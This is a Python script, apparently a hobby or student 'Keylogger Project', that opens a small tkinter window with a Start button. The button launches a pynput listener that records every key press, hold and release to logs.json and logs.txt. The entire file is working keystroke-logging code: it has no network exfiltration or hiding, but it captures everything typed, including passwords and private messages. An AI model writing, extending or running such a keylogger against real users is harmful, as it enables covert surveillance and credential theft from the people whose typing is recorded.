import tkinter as tk
from tkinter import *
from pynput import keyboard
import json
import threading

key_list=[]
x=False
key_strokes=""

def txt_file(key):
    with open('logs.txt','w+') as key_stroke:
        key_stroke.write(key)

def json_file(key_list):
    with open('logs.json','+wb') as key_log:
        key_list_bytes=json.dumps(key_list).encode()
        key_log.write(key_list_bytes)

def press(key):
    global x,key_list
    if x==False:
        key_list.append(
            {'Pressed': f'{key}'}
        )
        x=True
    if x==True:
        key_list.append(
            {'Held':f'{key}'}
        )
    json_file(key_list)

def release(key):
    global x,key_list,key_strokes
    key_list.append(
        {'Released':f'{key}'}
    )
    if x==True:
        x=False
    json_file(key_list)

    key_strokes=key_strokes+str(key)
    txt_file(str(key_strokes))

def action():
    print("[+]Running keylogger successfully!\nSaving the key logs in 'logs.json'")

    with keyboard.Listener(
        on_press=press,
        on_release=release) as listener:
        listener.join()

root = tk.Tk()
root.geometry("300x200")
root.title("Keylogger Project")
root.configure(bg="#1e1e1e")  

title = Label(
    root,
    text="Keylogger Project",
    font=("Verdana", 14, "bold"),
    fg="white",
    bg="#1e1e1e"
)
title.pack(pady=15)

status = Label(
    root,
    text="Status: Not Running",
    font=("Verdana", 10),
    fg="red",
    bg="#1e1e1e"
)
status.pack(pady=10)


def start_action():
    status.config(text="Status: Running", fg="lightgreen")
    t=threading.Thread(target=action,daemon=True)
    t.start()

start_btn = Button(
    root,
    text="Start Keylogger",
    command=start_action,
    font=("Verdana", 10, "bold"),
    bg="#00adb5",
    fg="white",
    activebackground="#007f85",
    width=18,
    relief="flat"
)
start_btn.pack(pady=20)

root.mainloop()
